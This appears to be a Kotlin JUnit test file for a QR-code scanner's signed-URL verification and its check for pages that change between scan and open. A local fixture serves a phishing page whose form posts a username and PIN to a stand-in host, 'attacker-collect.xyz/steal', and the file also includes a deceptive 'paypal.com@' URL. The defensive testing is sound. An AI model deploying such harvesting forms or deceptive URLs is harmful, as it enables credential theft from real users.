package com.example

import com.example.detection.AuthenticityStatus
import com.example.detection.DetectionEngine
import com.example.detection.DetectionInput
import com.example.detection.PayloadParser
import com.example.detection.QrAuthVerifier
import com.example.detection.QrShieldJwkSet
import com.example.detection.ScanSource
import com.example.detection.ToctouGate
import com.example.detection.Verdict
import com.example.network.HttpFetchConfig
import com.sun.net.httpserver.HttpServer
import org.junit.After
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Before
import org.junit.Test
import java.net.InetSocketAddress
import java.util.concurrent.atomic.AtomicBoolean

class QrAuthAndToctouTest {

    private val testHost = "portal.example.org"
    private lateinit var privKey: ByteArray

    @Before
    fun setup() {
        QrAuthVerifier.clearCache()
        val (priv, jwk) = QrAuthVerifier.generateIssuerKeyPair("k-2026", validDays = 30L)
        privKey = priv
        QrAuthVerifier.cacheIssuerKeys(testHost, QrShieldJwkSet(issuer = testHost, keys = listOf(jwk)))
    }

    @After
    fun teardown() {
        QrAuthVerifier.clearCache()
    }

    @Test
    fun n12ValidEd25519SignatureVerifiesAndStripsFragment() {
        val base = "https://$testHost/events/pass?id=42"
        val signed = QrAuthVerifier.signUrl(base, "k-2026", privKey)
        val parsed = PayloadParser.parse(signed)
        assertEquals(base, parsed.canonicalUrlWithoutFragment)

        val auth = QrAuthVerifier.verify(parsed, offlineOnly = true)
        assertEquals(AuthenticityStatus.A1_VERIFIED.name, auth.status)
        assertEquals(testHost, auth.signingDomain)

        val analysis = DetectionEngine.analyze(
            DetectionInput(rawPayload = signed, source = ScanSource.CAMERA, authenticity = auth)
        )
        assertEquals(AuthenticityStatus.A2_VERIFIED_TRUSTED.name, analysis.authenticity.status)
        assertEquals(Verdict.SAFE, analysis.verdict)
    }

    @Test
    fun n12RejectsTamperedUrlExpKidForeignDomainExpiredRevokedAndOfflineMissingKey() {
        val base = "https://$testHost/menu"
        val now = System.currentTimeMillis() / 1000L
        val signed = QrAuthVerifier.signUrl(base, "k-2026", privKey, iatSec = now - 60, expSec = now + 3600)

        // 1. Tamper URL
        val tamperedUrl = signed.replace("/menu", "/admin")
        assertEquals(AuthenticityStatus.AX_INVALID.name, QrAuthVerifier.verify(PayloadParser.parse(tamperedUrl), offlineOnly = true).status)

        // 2. Tamper exp claim
        val alteredExp = signed.replace("${now + 3600}", "${now + 9999}")
        assertEquals(AuthenticityStatus.AX_INVALID.name, QrAuthVerifier.verify(PayloadParser.parse(alteredExp), offlineOnly = true).status)

        // 3. Wrong kid
        val wrongKid = signed.replace("k-2026", "unknown-kid")
        assertEquals(AuthenticityStatus.AX_INVALID.name, QrAuthVerifier.verify(PayloadParser.parse(wrongKid), offlineOnly = true).status)

        // 4. Foreign domain key (key cached for evil.com cannot verify host portal.example.org)
        val (evilPriv, evilJwk) = QrAuthVerifier.generateIssuerKeyPair("evil-k")
        QrAuthVerifier.clearCache()
        QrAuthVerifier.cacheIssuerKeys(testHost, QrShieldJwkSet(issuer = "evil.com", keys = listOf(evilJwk)))
        val foreignSigned = QrAuthVerifier.signUrl(base, "evil-k", evilPriv)
        assertEquals(AuthenticityStatus.AX_INVALID.name, QrAuthVerifier.verify(PayloadParser.parse(foreignSigned), offlineOnly = true).status)

        // 5. Expired
        val (_, jwk2) = QrAuthVerifier.generateIssuerKeyPair("k-exp")
        val (privExp, jwkExp) = QrAuthVerifier.generateIssuerKeyPair("k-exp")
        QrAuthVerifier.cacheIssuerKeys(testHost, QrShieldJwkSet(issuer = testHost, keys = listOf(jwkExp)))
        val expiredSigned = QrAuthVerifier.signUrl(base, "k-exp", privExp, iatSec = now - 7200, expSec = now - 1000)
        assertEquals(AuthenticityStatus.AX_INVALID.name, QrAuthVerifier.verify(PayloadParser.parse(expiredSigned), offlineOnly = true, nowEpochSec = now).status)

        // 6. Revoked
        val revokedKey = jwk2.copy(kid = "k-rev", status = "revoked")
        QrAuthVerifier.cacheIssuerKeys(testHost, QrShieldJwkSet(issuer = testHost, keys = listOf(revokedKey)))
        val revokedSigned = QrAuthVerifier.signUrl(base, "k-rev", privExp)
        assertEquals(AuthenticityStatus.AX_INVALID.name, QrAuthVerifier.verify(PayloadParser.parse(revokedSigned), offlineOnly = true).status)

        // 7. Unsigned URL is neutral A0
        val unsignedAuth = QrAuthVerifier.verify(PayloadParser.parse("https://en.wikipedia.org/wiki/QR_code"), offlineOnly = true)
        assertEquals(AuthenticityStatus.A0_UNSIGNED.name, unsignedAuth.status)

        // 8. Offline without cached key is AX_INVALID (unverifiable offline)
        QrAuthVerifier.clearCache()
        val offlineMissing = QrAuthVerifier.verify(PayloadParser.parse(signed), offlineOnly = true)
        assertEquals(AuthenticityStatus.AX_INVALID.name, offlineMissing.status)
    }

    @Test
    fun n12SignedMaliciousUrlNeverOverridesBlockRule() {
        val evilHost = "paypal.com@login-verify-session.top"
        val (_, jwk) = QrAuthVerifier.generateIssuerKeyPair("evil-signer").let { (p, j) ->
            QrAuthVerifier.cacheIssuerKeys("login-verify-session.top", QrShieldJwkSet(issuer = "login-verify-session.top", keys = listOf(j)))
            p to j
        }
        val (p2, j2) = QrAuthVerifier.generateIssuerKeyPair("evil-signer-2")
        QrAuthVerifier.cacheIssuerKeys("login-verify-session.top", QrShieldJwkSet(issuer = "login-verify-session.top", keys = listOf(j2)))
        val maliciousUrl = "https://$evilHost/oauth/token"
        val signedMalicious = QrAuthVerifier.signUrl(maliciousUrl, j2.kid, p2)
        val parsed = PayloadParser.parse(signedMalicious)
        val auth = QrAuthVerifier.verify(parsed, offlineOnly = true)
        assertEquals(AuthenticityStatus.A1_VERIFIED.name, auth.status)

        val result = DetectionEngine.analyze(
            DetectionInput(rawPayload = signedMalicious, source = ScanSource.CAMERA, authenticity = auth)
        )
        assertEquals(Verdict.HIGHLY_MALICIOUS, result.verdict)
    }

    @Test
    fun n13ToctouDetectsPostScanWeaponizationFlipAndFailsClosedOnTimeout() {
        val flippedToPhish = AtomicBoolean(false)
        val server = HttpServer.create(InetSocketAddress("127.0.0.1", 0), 0)
        server.createContext("/event") { exchange ->
            val html = if (!flippedToPhish.get()) {
                "<html><body><h1>City Parking Info</h1><p>Zone A rates apply.</p></body></html>"
            } else {
                """
                <html><body>
                  <h1>Verify Card to Pay Fine</h1>
                  <form action="https://attacker-collect.xyz/steal" method="POST">
                    <input type="text" name="user" />
                    <input type="password" name="pin" />
                  </form>
                </body></html>
                """.trimIndent()
            }
            val bytes = html.toByteArray(Charsets.UTF_8)
            exchange.sendResponseHeaders(200, bytes.size.toLong())
            exchange.responseBody.use { it.write(bytes) }
        }
        server.start()
        try {
            val port = server.address.port
            val fixtureUrl = "http://127.0.0.1:$port/event"
            val cfg = HttpFetchConfig(
                timeoutMs = 2500,
                httpsOnly = false,
                productionMode = false,
                fixtureHosts = setOf("127.0.0.1"),
            )

            val scanSnapshot = ToctouGate.captureSnapshot(fixtureUrl, cfg)
            assertFalse(scanSnapshot.hasPasswordField)

            // Clean open check (no flip)
            val cleanDiff = ToctouGate.evaluateOpenTimeGate(fixtureUrl, scanSnapshot, cfg)
            assertFalse(cleanDiff.hasDrift)
            assertFalse(cleanDiff.timedOutOrFailed)

            // Now simulate late server-side cloaking / flip between scan & open!
            flippedToPhish.set(true)
            val driftDiff = ToctouGate.evaluateOpenTimeGate(fixtureUrl, scanSnapshot, cfg)
            assertTrue(driftDiff.hasDrift)
            assertFalse(driftDiff.timedOutOrFailed)
            assertTrue(driftDiff.changes.any { it.contains("password", ignoreCase = true) })
            assertTrue(driftDiff.changes.any { it.contains("Cross-origin form action", ignoreCase = true) })

            // Failure / timeout fail-closed test (closed port / refused connection)
            val unreachableDiff = ToctouGate.evaluateOpenTimeGate("http://127.0.0.1:1/unreachable", scanSnapshot, cfg)
            assertTrue(unreachableDiff.timedOutOrFailed)
        } finally {
            server.stop(0)
        }
    }
}
